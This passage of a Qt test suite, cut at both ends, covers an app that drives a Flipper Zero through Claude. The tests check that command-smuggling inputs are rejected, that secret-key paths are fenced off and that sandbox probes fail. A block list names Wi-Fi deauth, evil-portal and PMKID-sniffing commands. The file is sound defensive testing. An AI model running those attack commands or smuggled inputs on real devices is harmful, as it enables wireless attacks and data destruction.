        QCOMPARE(call("close_app", {}).value("data").toObject().value("closed").toBool(), true);
        QCOMPARE(call("flipper_status", {}).value("data").toObject().value("running_app").toString(), QString("Camera Suite"));
        port->replies["loader close"] = "Application \"Camera Suite\" has to be closed manually";
        QCOMPARE(call("close_app", {}).value("error").toObject().value("code").toString(), QString("not_closed"));
    }

    void buttonsArePressedInOrder()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info input";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        flipper.setMirror(false);
        const int before = port->written.size();

        QJsonObject result;
        flipper.call("press_buttons", {{"buttons", QJsonArray{"down", "ok", "long_back"}}},
                     [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QCOMPARE(result.value("data").toObject().value("pressed").toInt(), 3);
        QCOMPARE(port->written.mid(before),
                 QStringList({"input send down press", "input send down short", "input send down release",
                              "input send ok press", "input send ok short", "input send ok release",
                              "input send back press", "input send back long", "input send back release"}));

        const int after = port->written.size();
        for (const QJsonArray &buttons : {QJsonArray{"ok", "enter"}, QJsonArray{"ok; loader close"}, QJsonArray{}}) {
            result = {};
            flipper.call("press_buttons", {{"buttons", buttons}}, [&result](const QJsonObject &reply) { result = reply; });
            QCOMPARE(result.value("error").toObject().value("code").toString(), QString("bad_args"));
        }
        QCOMPARE(port->written.size(), after);
    }

    void theScreenCanBeLookedAt()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        auto *port = new FakePort;
        port->replies["help"] = "help info input";
        port->screen[128 + 5] = 0x02; // x=5, y=9
        backend.flipper().attach(port);
        QTRY_VERIFY(backend.flipper().connected());

        // Straight after a press the port is on the CLI; the look waits for
        // the frame that comes once the stream is back.
        QJsonObject pressed, result;
        backend.runTool("press_buttons", {{"buttons", QJsonArray{"ok"}}}, [&pressed](const QJsonObject &reply) { pressed = reply; });
        QTRY_VERIFY(!pressed.isEmpty());
        backend.runTool("look_at_screen", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY_WITH_TIMEOUT(!result.isEmpty(), 4000);
        QVERIFY(result.value("ok").toBool());
        QImage picture;
        QVERIFY(picture.loadFromData(QByteArray::fromBase64(result.value("image_png_base64").toString().toLatin1()), "PNG"));
        QCOMPARE(picture.size(), QSize(512, 256));
        QCOMPARE(picture.pixel(22, 38), qRgb(0, 0, 0));
        QCOMPARE(picture.pixel(30, 38), qRgb(255, 255, 255));
        QVERIFY(!backend.flipper().busy());

        // The picture reaches Claude as an image, not as text.
        FakeClaude claude;
        claude.script << FakeClaude::message({FakeClaude::toolUse("t1", "look_at_screen", {})}, "tool_use")
                      << FakeClaude::message({FakeClaude::toolUse("t2", "respond", {{"mood", "happy"}, {"line", "A dot."}})}, "tool_use");
        Brain brain;
        QJsonObject reply;
        connect(&brain, &Brain::responded, this, [&reply](const QJsonObject &input) { reply = input; });
        connect(&brain, &Brain::toolRequested, this, [&brain, result](const QString &id, const QString &, const QJsonObject &) {
            brain.provideToolResult(id, result);
        });
        brain.ask("what's on the screen?", {}, "", "English");
        QTRY_VERIFY(!reply.isEmpty());
        const QJsonArray content = claude.requests[1].value("messages").toArray()[2].toObject()
                                       .value("content").toArray()[0].toObject().value("content").toArray();
        QCOMPARE(content.size(), 2);
        QVERIFY(!content[0].toObject().value("text").toString().contains("image_png_base64"));
        QCOMPARE(content[1].toObject().value("source").toObject().value("media_type").toString(), QString("image/png"));
    }

    void infraredFilesBecomeTxCommands()
    {
        const QJsonArray remote = Analysis::parseIrFile(
            "Filetype: IR signals file\nVersion: 1\n#\nname: Power\ntype: parsed\nprotocol: NEC\n"
            "address: 04 00 00 00\ncommand: 08 00 00 00\n#\nname: Mute\ntype: raw\nfrequency: 38000\n"
            "duty_cycle: 0.330000\ndata: 9000 4500 560 560\n#\nname: Wide\ntype: parsed\nprotocol: NECext\n"
            "address: 86 FF 00 00\ncommand: 1B E4 00 00\n");
        QCOMPARE(remote.size(), 3);
        QCOMPARE(Analysis::irTxArguments(remote[0].toObject()), QString("NEC 4 8"));
        QCOMPARE(Analysis::irTxArguments(remote[1].toObject()), QString("RAW F:38000 DC:33 9000 4500 560 560"));
        QCOMPARE(Analysis::irTxArguments(remote[2].toObject()), QString("NECext FF86 E41B"));
        QCOMPARE(Analysis::irTxArguments({{"protocol", "Samsung32"}, {"address", "0x07"}, {"command", "0x02"}}),
                 QString("Samsung32 07 02"));
        // Nothing that isn't a protocol word and two hex numbers gets through.
        for (const QJsonObject &bad : {QJsonObject{{"protocol", "NEC 1 2\rloader close"}, {"address", "1"}, {"command", "2"}},
                                      QJsonObject{{"protocol", "NEC"}, {"address", "zz"}, {"command", "2"}},
                                      QJsonObject{{"protocol", "RAW"}, {"address", "1"}, {"command", "2"}},
                                      QJsonObject{{"type", "raw"}, {"frequency", 38000}, {"duty_cycle", 33}, {"samples", "1 2; x"}},
                                      QJsonObject{}})
            QVERIFY(Analysis::irTxArguments(bad).isEmpty());
    }

    void infraredIsSentThroughTheFlipper()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info ir storage";
        port->replies["ir tx NEC 04 08"] = "";
        port->replies["ir tx NEC 4 8"] = "";
        port->replies["ir tx Bogus 1 2"] = "Wrong arguments.\r\nUsage:\r\n\tir rx [raw]";
        port->replies["storage read /ext/infrared/Tv.ir"] =
            "Size: 120\r\nFiletype: IR signals file\nVersion: 1\n#\nname: Power\ntype: parsed\nprotocol: NEC\n"
            "address: 04 00 00 00\ncommand: 08 00 00 00\n";
        port->replies["ir universal list tv"] = "Valid signals:\r\n\tPower\r\n\tVol_up\r\n\tMute";
        port->replies["ir universal list fridge"] = "Invalid remote name.";
        port->replies["ir universal tv Power"] = "Sending 212 signal(s)...\r\nPress Ctrl-C to stop.\r\n\r99% complete.";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        flipper.setMirror(false);

        const auto call = [&flipper](const QString &name, const QJsonObject &args) {
            QJsonObject result;
            flipper.call(name, args, [&result](const QJsonObject &reply) { result = reply; });
            [&] { QTRY_VERIFY(!result.isEmpty()); }();
            return result;
        };

        QVERIFY(call("ir_send", {{"protocol", "NEC"}, {"address", "0x04"}, {"command", "0x08"}}).value("ok").toBool());
        QVERIFY(port->written.contains("ir tx NEC 04 08"));
        QCOMPARE(call("ir_send", {{"protocol", "Bogus"}, {"address", "1"}, {"command", "2"}})
                     .value("error").toObject().value("message").toString(),
                 QString("The Flipper wouldn't send that: Wrong arguments."));

        // A saved remote: listed without a signal, sent with one.
        QCOMPARE(call("ir_send", {{"path", "/ext/infrared/Tv.ir"}}).value("data").toObject().value("signals").toArray(),
                 QJsonArray({"Power"}));
        QVERIFY(!port->written.contains("ir tx NEC 4 8"));
        QVERIFY(call("ir_send", {{"path", "/ext/infrared/Tv.ir"}, {"signal", "power"}}).value("ok").toBool());
        QVERIFY(port->written.contains("ir tx NEC 4 8"));
        QVERIFY(call("ir_send", {{"path", "/ext/infrared/Tv.ir"}, {"signal", "Eject"}})
                    .value("error").toObject().value("message").toString().contains("Power"));
        QCOMPARE(call("ir_send", {{"path", "/ext/u2f/key.ir"}}).value("error").toObject().value("code").toString(),
                 QString("bad_args"));

        QCOMPARE(call("ir_universal", {{"remote", "tv"}}).value("data").toObject().value("signals").toArray(),
                 QJsonArray({"Power", "Vol_up", "Mute"}));
        QCOMPARE(call("ir_universal", {{"remote", "fridge"}}).value("error").toObject().value("code").toString(),
                 QString("bad_args"));
        QCOMPARE(call("ir_universal", {{"remote", "tv"}, {"signal", "Power"}}).value("data").toObject()
                     .value("codes_sent").toInt(), 212);
        QCOMPARE(call("ir_universal", {{"remote", "tv"}, {"signal", "Power; loader close"}})
                     .value("error").toObject().value("code").toString(), QString("bad_args"));
        QVERIFY(!flipper.busy());
    }

    void screenIsMirroredAndYieldsToCommands()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "Available commands:\r\n\x1b[32mbt  info  rfid  buzzer\x1b[0m";
        port->replies["rfid read"] = "Reading RFID...\r\nPress Ctrl+C to abort\r\nEM4100 1A00C0FFEE\r\n";
        port->streaming << "rfid read";
        // One lit pixel at x=5, y=9: second row of bytes, column 5, bit 1.
        port->screen[128 + 5] = 0x02;
        QSignalSpy frames(&flipper, &Flipper::frame);
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());

        // Left idle, the port switches to RPC and the screen starts streaming.
        QTRY_VERIFY_WITH_TIMEOUT(!frames.isEmpty(), 3000);
        const QImage image = Lcd::fromScreenFrame(frames.last().at(0).toByteArray());
        QCOMPARE(qAlpha(image.pixel(5, 9)), 255);
        QCOMPARE(qAlpha(image.pixel(5, 8)), 0);
        QCOMPARE(qAlpha(image.pixel(6, 9)), 0);

        // A tool call stops the stream, runs on the CLI, and the stream resumes.
        QJsonObject result;
        flipper.call("rfid_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QVERIFY(result.value("ok").toBool());
        const int stop = port->written.indexOf("<stop>"), read = port->written.indexOf("rfid read");
        QVERIFY(stop > 0 && read > stop);
        frames.clear();
        QTRY_VERIFY_WITH_TIMEOUT(!frames.isEmpty(), 3000);

        // Chirps go out as buzzer commands, since this help lists `buzzer`.
        QVERIFY(flipper.canBeep());
        flipper.beep(1319.4, 30);
        QTRY_VERIFY(port->written.contains("buzzer freq 1319 30ms"));
    }

    void aFlipperLeftInRpcIsBroughtBack()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info rfid";
        port->startInRpc();
        flipper.setMirror(false);
        flipper.attach(port);
        // The first `help` goes nowhere; the session is ended and it is asked again.
        QTRY_VERIFY_WITH_TIMEOUT(flipper.connected(), 8000);
        QVERIFY(port->written.contains("<stop>"));
        QVERIFY(flipper.problem().isEmpty());
    }

    void rpcFramesSurviveSplitReads()
    {
        const QByteArray pixels(1024, '\x5a');
        const QByteArray message = FakePort::frameMessage(pixels);
        // An unrelated reply first (command_id 1, empty), then a frame cut in two.
        QByteArray buffer = QByteArray::fromHex("0408012200") + message.left(500);
        QVERIFY(Flipper::takeFrames(buffer).isEmpty());
        buffer += message.mid(500);
        const QList<QByteArray> frames = Flipper::takeFrames(buffer);
        QCOMPARE(frames.size(), 1);
        QCOMPARE(frames[0], pixels);
        QVERIFY(buffer.isEmpty());
        QCOMPARE(Flipper::rpcMessage(1, 20), QByteArray::fromHex("050801a20100"));
        QCOMPARE(Flipper::rpcMessage(2, 19), QByteArray::fromHex("0508029a0100"));
    }

    void everyMoodHasARealAnimation()
    {
        for (const QString &mood : Chirp::moods()) {
            const Lcd::Animation animation = Lcd::load(":/dolphin/" + Lcd::animationFor(mood));
            QVERIFY2(!animation.frames.isEmpty(), qPrintable(mood));
            QCOMPARE(animation.frames.first().size(), QSize(128, 64));
            QCOMPARE(animation.rate, 2);
        }
        // The idle animation is 47 rows tall, so it sits at the bottom.
        const QImage idle = Lcd::load(":/dolphin/L1_Tv_128x47").frames.first();
        bool inkAbove = false;
        for (int y = 0; y < 64 - 47; ++y)
            for (int x = 0; x < 128; ++x)
                inkAbove = inkAbove || qAlpha(idle.pixel(x, y)) > 0;
        QVERIFY(!inkAbove);
    }

    // --- SD card, Wi-Fi, sandbox ---

    void storagePathsAreFenced()
    {
        QVERIFY(Analysis::storagePathAllowed("/ext"));
        QVERIFY(Analysis::storagePathAllowed("/ext/subghz/Garage door (1).sub"));
        QVERIFY(!Analysis::storagePathAllowed("/int/bt.keys"));
        QVERIFY(!Analysis::storagePathAllowed("/ext/../int"));
        QVERIFY(!Analysis::storagePathAllowed("/ext/nfc/a.nfc\rstorage remove /ext"));
        QVERIFY(!Analysis::storagePathAllowed("/ext/nfc; rm"));
        // Where keys and one-time-password seeds live.
        QVERIFY(!Analysis::storagePathAllowed("/ext/u2f/key.u2f"));
        QVERIFY(!Analysis::storagePathAllowed("/ext/apps_data/totp/totp.conf"));
        QVERIFY(!Analysis::storagePathAllowed("/ext/.int/bt.keys"));
        QVERIFY(Analysis::storagePathAllowed("/ext/u2f_notes"));
    }

    void storageOutputIsParsed()
    {
        const QJsonArray entries = Analysis::parseStorageList(
            "storage list /ext/infrared\r\n\t[F] Samsung.ir 2418b\r\n\t[D] assets\r\n\t[F] My remote.ir 123b\r\n\r\n>: ");
        QCOMPARE(entries.size(), 3);
        QCOMPARE(entries[0].toObject().value("size").toInt(), 2418);
        QCOMPARE(entries[1].toObject().value("type").toString(), QString("dir"));
        QCOMPARE(entries[2].toObject().value("name").toString(), QString("My remote.ir"));

        const QByteArray content = Analysis::parseStorageRead(
            "storage read /ext/infrared/Remote.ir\r\nSize: 41\r\nFiletype: IR signals file\nVersion: 1\nname: Roku\n\r\n\r\n>: ");
        QCOMPARE(content, QByteArray("Filetype: IR signals file\nVersion: 1\nname: Roku\n").left(41));
        QVERIFY(Analysis::parseStorageRead("Storage error: file/dir not exist\r\n>: ").isNull());

        const QJsonObject facts = Analysis::describeFile("Remote.ir", "Filetype: IR signals file\nVersion: 1\nname: Roku\nprotocol: NECext\n");
        QCOMPARE(facts.value("protocol").toString(), QString("IR signals file"));
        QCOMPARE(facts.value("header").toObject().value("protocol").toString(), QString("NECext"));
    }

    void wifiScanKeepsOneEntryPerAccessPoint()
    {
        const QJsonArray networks = Analysis::parseWifiScan(
            "#scanap\r\nStarting AP scan. Stop with stopscan\r\n"
            "RSSI: -86 Ch: 5 BSSID: AA:BB:CC:00:00:01 ESSID: Cafe\r\nBeacon: 31 14 1 4266631\r\n"
            "RSSI: -60 Ch: 11 BSSID: aa:bb:cc:00:00:02 ESSID: Home network\r\n"
            "RSSI: -70 Ch: 5 BSSID: aa:bb:cc:00:00:01 ESSID: Cafe\r\n"
            "RSSI: -90 Ch: 1 BSSID: aa:bb:cc:00:00:03 ESSID: \r\n#stopscan\r\n");
        QCOMPARE(networks.size(), 3);
        QCOMPARE(networks[0].toObject().value("ssid").toString(), QString("Home network"));
        QCOMPARE(networks[0].toObject().value("frequency_mhz").toInt(), 2462);
        QCOMPARE(networks[1].toObject().value("rssi").toInt(), -70); // the stronger of the two sightings
        QCOMPARE(networks[2].toObject().value("ssid").toString(), QString());
    }

    void wifiScanFlagsANameOnTwoBssids()
    {
        // One SSID broadcast from two different BSSIDs looks like an evil twin;
        // a lone network and the nameless (hidden) ones are not flagged.
        const QJsonArray networks = Analysis::parseWifiScan(
            "RSSI: -40 Ch: 6 BSSID: aa:bb:cc:00:00:01 ESSID: Home\r\n"
            "RSSI: -55 Ch: 11 BSSID: de:ad:be:ef:00:02 ESSID: Home\r\n"
            "RSSI: -60 Ch: 1 BSSID: aa:bb:cc:00:00:03 ESSID: Neighbor\r\n"
            "RSSI: -80 Ch: 1 BSSID: aa:bb:cc:00:00:04 ESSID: \r\n"
            "RSSI: -85 Ch: 1 BSSID: aa:bb:cc:00:00:05 ESSID: \r\n");
        QHash<QString, bool> twin;
        for (const auto &value : networks) {
            const QJsonObject net = value.toObject();
            twin[net.value("bssid").toString()] = net.value("duplicate_ssid").toBool();
        }
        QVERIFY(twin.value("aa:bb:cc:00:00:01"));   // Home, seen twice
        QVERIFY(twin.value("de:ad:be:ef:00:02"));   // Home, the other BSSID
        QVERIFY(!twin.value("aa:bb:cc:00:00:03"));  // Neighbor, seen once
        QVERIFY(!twin.value("aa:bb:cc:00:00:04"));  // hidden, empty name not matched to the other hidden one
    }

    void deauthWatchNamesTheTargetedNetwork()
    {
        // Three frames hammer one BSSID and one hits another; the watch counts
        // the frames and ranks the targets, busiest first. The broadcast
        // address and the board's own banner are not targets.
        const QJsonObject watch = Analysis::parseDeauthWatch(
            "#sniffdeauth\r\nStarting Deauth sniff. Stop with stopscan\r\n"
            "RSSI: -40 FROM: aa:bb:cc:00:00:01 TO: ff:ff:ff:ff:ff:ff reason 7\r\n"
            "RSSI: -42 FROM: aa:bb:cc:00:00:01 TO: 11:22:33:44:55:66 reason 7\r\n"
            "RSSI: -44 FROM: aa:bb:cc:00:00:01 TO: 11:22:33:44:55:66 reason 7\r\n"
            "RSSI: -70 FROM: de:ad:be:ef:00:09 TO: ff:ff:ff:ff:ff:ff reason 1\r\n"
            "> \r\nWEXXY_DONE\r\n");
        QCOMPARE(watch.value("deauth_frames_seen").toInt(), 4);
        const QJsonArray targets = watch.value("targets").toArray();
        QVERIFY(!targets.isEmpty());
        QCOMPARE(targets.first().toObject().value("bssid").toString(), QString("aa:bb:cc:00:00:01"));
        QCOMPARE(targets.first().toObject().value("frames").toInt(), 3);
        // The broadcast address is never reported as a network under attack.
        for (const auto &value : targets)
            QVERIFY(value.toObject().value("bssid").toString() != "ff:ff:ff:ff:ff:ff");
    }

    void wifiOnlyEverListens()
    {
        QVERIFY(Flipper::wifiCommandAllowed("scanap"));
        QVERIFY(Flipper::wifiCommandAllowed("sniffdeauth"));
        // Everything that transmits, impersonates, or gathers cracking
        // material or other people's devices has no script at all.
        for (const QString command : {"attack -t deauth", "attack -t beacon -r", "evilportal -c start", "blespam -t all",
                                      "sniffpmkid", "sniffpmkid -d", "scansta", "sniffprobe", "sniffraw", "sniffpwn",
                                      "scanap\nattack -t deauth", "ssid -a -g 20"}) {
            QVERIFY2(!Flipper::wifiCommandAllowed(command), qPrintable(command));
            QVERIFY(Flipper::wifiScript(command, 5).isEmpty());
        }
        const QString script = Flipper::wifiScript("scanap", 500);
        QVERIFY(script.contains("s.write(\"scanap\\n\")"));
        QVERIFY(script.contains("t<300")); // capped at 60 seconds
        QVERIFY(!script.contains('\n'));
        QCOMPARE(script.count("s.write("), 3); // stopscan, the command, stopscan
    }

    void wifiScanRunsThroughTheFlipper()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info storage js";
        const QString write = "storage write /ext/apps_data/wexxy/wifi.js";
        port->replies[write] = "Just write your text data. New line by Ctrl+Enter, exit by Ctrl+C.\r\n";
        port->streaming << write;
        port->replies["js /ext/apps_data/wexxy/wifi.js"] =
            "Running script\r\n#scanap\r\nStarting AP scan. Stop with stopscan\r\n"
            "RSSI: -61 Ch: 6 BSSID: aa:bb:cc:00:00:09 ESSID: Test net\r\n#stopscan\r\nWEXXY_DONE\r\nScript done!";
        flipper.setMirror(false);
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());

        QJsonObject result;
        flipper.call("wifi_scan", {{"seconds", 3}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QVERIFY(result.value("ok").toBool());
        QCOMPARE(result.value("data").toObject().value("networks").toArray().size(), 1);
        QCOMPARE(QString::fromUtf8(port->typed), Flipper::wifiScript("scanap", 3));

        // A quiet deauth watch reports nothing, however chatty the board is.
        port->replies["js /ext/apps_data/wexxy/wifi.js"] =
            "Running script\r\n#stopscan\r\n#sniffdeauth\r\nStarting Deauth sniff. Stop with stopscan\r\n> \r\nWEXXY_DONE\r\nScript done!";
        result = {};
        flipper.call("wifi_deauth_watch", {{"seconds", 3}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QCOMPARE(result.value("data").toObject().value("deauth_frames_seen").toInt(), 0);
        QCOMPARE(QString::fromUtf8(port->typed).right(Flipper::wifiScript("sniffdeauth", 3).size()), Flipper::wifiScript("sniffdeauth", 3));

        // Without the board, Marauder's echo is missing and that is said.
        port->replies["js /ext/apps_data/wexxy/wifi.js"] = "Running script\r\nWEXXY_DONE\r\nScript done!";
        result = {};
        flipper.call("wifi_scan", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("not_supported"));
    }

    void filesArePulledIntoTheLibraryAndTheSandbox()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        auto *port = new FakePort;
        port->replies["help"] = "help info storage";
        port->replies["storage stat /ext/infrared/Remote.ir"] = "File, size: 51b";
        port->replies["storage read /ext/infrared/Remote.ir"] = "Size: 51\r\nFiletype: IR signals file\nVersion: 1\nname: Roku\n\n";
        port->replies["storage list /ext/infrared"] = "\t[F] Remote.ir 51b\r\n\t[D] assets";
        backend.flipper().setMirror(false);
        backend.flipper().attach(port);
        QTRY_VERIFY(backend.flipper().connected());
        QTRY_VERIFY(!backend.flipper().busy());

        QJsonObject listed;
        backend.runTool("list_files", {{"path", "/ext/infrared"}}, [&listed](const QJsonObject &reply) { listed = reply; });
        QTRY_VERIFY(!listed.isEmpty());
        QCOMPARE(listed.value("data").toObject().value("entries").toArray().size(), 2);

        QJsonObject pulled;
        backend.runTool("pull_file", {{"path", "/ext/infrared/Remote.ir"}}, [&pulled](const QJsonObject &reply) { pulled = reply; });
        QTRY_VERIFY(!pulled.isEmpty());
        QVERIFY(pulled.value("ok").toBool());
        const QJsonObject data = pulled.value("data").toObject();
        const int id = pulled.value("capture_id").toInt();
        QVERIFY(id > 0);
        QVERIFY(!data.contains("content_base64"));
        QCOMPARE(data.value("sandbox_path").toString(), QString("/work/Remote.ir"));
        QVERIFY(QFile::exists(QString("%1/files/%2-Remote.ir").arg(dir.path()).arg(id)));

        // A secret path is refused before anything is sent to the Flipper.
        const int before = port->written.size();
        QJsonObject refused;
        backend.runTool("pull_file", {{"path", "/ext/u2f/key.u2f"}}, [&refused](const QJsonObject &reply) { refused = reply; });
        QCOMPARE(refused.value("error").toObject().value("code").toString(), QString("bad_args"));
        QCOMPARE(port->written.size(), before);

        if (!backend.sandbox().problem().isEmpty())
            QSKIP("bubblewrap is not installed");
        QJsonObject ran;
        backend.runTool("run_command", {{"command", "head -1 Remote.ir"}}, [&ran](const QJsonObject &reply) { ran = reply; });
        QTRY_VERIFY_WITH_TIMEOUT(!ran.isEmpty(), 10000);
        QCOMPARE(ran.value("output").toString().trimmed(), QString("Filetype: IR signals file"));
    }

    void sandboxHasWallsOnEverySide()
    {
        QTemporaryDir dir;
        Sandbox sandbox(dir.path() + "/sandbox");
        if (!sandbox.problem().isEmpty())
            QSKIP("bubblewrap is not installed");
        const auto run = [&sandbox](const QString &command, int seconds = 20) {
            QJsonObject result;
            sandbox.run(command, seconds, [&result](const QJsonObject &reply) { result = reply; });
            (void)QTest::qWaitFor([&result] { return !result.isEmpty(); }, 30000);
            return result;
        };
        qputenv("ANTHROPIC_API_KEY", "secret-for-the-test");

        QCOMPARE(run("echo hello && pwd").value("output").toString(), QString("hello\n/work\n"));
        // None of Wexxy's environment, the API key above all.
        QCOMPARE(run("echo \"[$ANTHROPIC_API_KEY]\"; env | grep -c ANTHROPIC").value("output").toString(), QString("[]\n0\n"));
        // No home directory and none of the user's files.
        QVERIFY(run("ls /home 2>&1; ls " + QDir::homePath() + " 2>&1").value("output").toString().contains("No such file"));
        QVERIFY(run("cat /etc/passwd").value("exit_code").toInt() != 0);
        // The system is read-only.
        QVERIFY(run("touch /usr/bin/x").value("exit_code").toInt() != 0);
        // No network: not even a route out.
        QVERIFY(run("python3 -c \"import socket; socket.create_connection(('1.1.1.1', 53), 3)\"").value("exit_code").toInt() != 0);
        // Only its own processes.
        QVERIFY(run("ls /proc | grep -c '^[0-9]'").value("output").toString().trimmed().toInt() < 6);

        // Files last between commands, in the scratch folder only.
        run("echo kept > note.txt");
        QCOMPARE(run("cat note.txt").value("output").toString(), QString("kept\n"));
        QVERIFY(QFile::exists(sandbox.directory() + "/note.txt"));

        // Runaway commands are stopped, and runaway output is cut.
        const QJsonObject slow = run("sleep 30", 1);
        QVERIFY(slow.value("timed_out").toBool());
        const QJsonObject loud = run("yes | head -c 200000");
        QVERIFY(loud.value("truncated").toBool());
        QCOMPARE(loud.value("output").toString().size(), Sandbox::MaxOutput);
        QCOMPARE(run("exit 7").value("exit_code").toInt(), 7);
        qunsetenv("ANTHROPIC_API_KEY");

        // Names can't climb out of the scratch folder.
        QCOMPARE(sandbox.place("../../escape.txt", "x"), QString("/work/escape.txt"));
        QVERIFY(!QFile::exists(dir.path() + "/escape.txt"));
        QVERIFY(sandbox.place(".bashrc", "x").isEmpty());
    }

    // --- backend ---

    void byteCardsRenderFromTheCapture()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        const int id = backend.captures().add(Analysis::lfrfid("EM4100", QByteArray::fromHex("1A00C0FFEE")));

        const QJsonArray cards{
            QJsonObject{{"type", "bits"}, {"title", "Frame"}, {"capture_id", id},
                        {"rows", QJsonArray{QJsonArray{"made up", "1010"}}}},
            QJsonObject{{"type", "hex"}, {"title", "Bytes"}, {"capture_id", id}},
            QJsonObject{{"type", "bits"}, {"title", "Missing"}, {"capture_id", 999}},
            QJsonObject{{"type", "explain"}, {"title", "Why"},
                        {"levels", QJsonObject{{"basics", "a"}, {"bytes", "b"}, {"protocol", "c"}}}},
        };
        const QVariantList resolved = backend.resolveCards(cards);
        QCOMPARE(resolved.size(), 4);
        // The model's own rows are ignored; the frame comes from the library.
        const QVariantList bits = resolved[0].toMap().value("rows").toList();
        QCOMPARE(bits.size(), 13);
        QCOMPARE(bits[0].toStringList(), QStringList({"header", "111111111"}));
        QCOMPARE(resolved[1].toMap().value("rows").toList()[0].toStringList()[1], QString("1A 00 C0 FF EE"));
        QCOMPARE(resolved[2].toMap().value("type").toString(), QString("alert"));
        QCOMPARE(resolved[3].toMap().value("levels").toStringList(), QStringList({"a", "b", "c"}));

        QVERIFY(Backend::cardMarkdown(resolved[0].toMap()).startsWith("### Frame\n\n- `header  111111111`"));
    }

    // --- desktop ---

    void windowsAreListedWithFocusAndVisibility()
    {
        const QJsonObject data = Desktop::windowsFrom(desktopClients(), desktopMonitors());
        const QJsonArray windows = data.value("windows").toArray();
        QCOMPARE(windows.size(), 3); // the unmapped one is left out
        QCOMPARE(windows.at(0).toObject().value("app").toString(), QString("chromium"));
        QCOMPARE(windows.at(0).toObject().value("focused").toBool(), true);
        QCOMPARE(windows.at(0).toObject().value("on_screen").toBool(), true);
        QCOMPARE(windows.at(1).toObject().value("on_screen").toBool(), false); // workspace 2
        QCOMPARE(windows.at(1).toObject().value("workspace").toString(), QString("2"));
        QCOMPARE(windows.at(2).toObject().value("on_screen").toBool(), true); // the special workspace is up
        QCOMPARE(data.value("screens").toArray().at(0).toObject().value("name").toString(), QString("eDP-1"));
    }

    void onlyWhatIsShowingCanBeCaptured()
    {
        QString what, error;
        QCOMPARE(Desktop::grimArguments(desktopClients(), desktopMonitors(), "", &what, &error),
                 QStringList({"-o", "eDP-1", "-"}));
        QCOMPARE(what, QString("screen eDP-1"));
        QCOMPARE(Desktop::grimArguments(desktopClients(), desktopMonitors(), "0xa1", &what, &error),
                 QStringList({"-g", "10,36 900x700", "-"}));
        QVERIFY(what.contains("Inbox"));
        QVERIFY(Desktop::grimArguments(desktopClients(), desktopMonitors(), "0xb2", &what, &error).isEmpty());
        QVERIFY(error.contains("workspace 2"));
        QVERIFY(Desktop::grimArguments(desktopClients(), desktopMonitors(), "0xdead", &what, &error).isEmpty());
        QVERIFY(error.contains("list_windows"));
    }

    void picturesAreShrunkToFit()
    {
        const auto png = [](int width, int height) {
            QImage image(width, height, QImage::Format_RGB32);
            image.fill(Qt::white);
            QByteArray bytes;
            QBuffer buffer(&bytes);
            buffer.open(QIODevice::WriteOnly);
            image.save(&buffer, "PNG");
            return bytes;
        };
        QSize size;
        QVERIFY(!Desktop::fitForModel(png(3840, 2160), &size).isEmpty());
        QCOMPARE(size, QSize(1920, 1080));
        Desktop::fitForModel(png(800, 600), &size);
        QCOMPARE(size, QSize(800, 600));
        QVERIFY(Desktop::fitForModel("not a picture").isEmpty());
    }

    void desktopToolsAreOffOutsideARealSession()
    {
        Desktop desktop(false);
        QVERIFY(desktop.tools().isEmpty());
        QJsonObject result;
        desktop.call("look_at_desktop", {}, [&result](const QJsonObject &answer) { result = answer; });
        QCOMPARE(result.value("ok").toBool(), false);
        QVERIFY(Desktop::handles("read_selection"));
        QVERIFY(!Desktop::handles("rfid_read"));

        // A failed look still lands in the card of what he did.
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        QVERIFY(backend.desktopLine().contains("can't see"));
        backend.runTool("look_at_desktop", {}, [](const QJsonObject &) {});
        backend.show({{"mood", "happy"}, {"line", "Hi!"}});
        QCOMPARE(backend.cards().last().toMap().value("rows").toList().first().toStringList().first(),
                 QString("look_at_desktop"));
    }

    void noteCardsCarryProse()
    {
        QString error;
        const QJsonObject note{{"type", "note"}, {"title", "Suggested rewrite"}, {"text", "Dear team,"}};
        QVERIFY(Brain::validateRespond({{"mood", "happy"}, {"line", "Hi!"}, {"cards", QJsonArray{note}}}, &error));
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        const QVariantList resolved = backend.resolveCards({note});
        QCOMPARE(resolved[0].toMap().value("text").toString(), QString("Dear team,"));
        QCOMPARE(Backend::cardMarkdown(resolved[0].toMap()), QString("### Suggested rewrite\n\nDear team,\n"));
    }

    void notesAreKeptBetweenSessions()
    {
        QTemporaryDir dir;
        {
            Notes notes(dir.path());
            QString error;
            QCOMPARE(notes.add("  The blue fob   opens the garage. ", &error), 1);
            QCOMPARE(notes.add("Prefers short answers."), 2);
            QCOMPARE(notes.add(QString(301, 'a'), &error), -1);
            QVERIFY(error.contains("300"));
            QVERIFY(notes.remove(1));
            QVERIFY(!notes.remove(1));
        }
        Notes again(dir.path());
        QCOMPARE(again.all().size(), 1);
        QVERIFY(again.asPrompt().startsWith("- [2] Prefers short answers."));

        // Through his own tools, and shown with the reply like anything he does.
        Backend backend(dir.path(), false);
        QJsonObject result;
        backend.runTool("remember", {{"note", "The TV is a Samsung."}}, [&result](const QJsonObject &r) { result = r; });
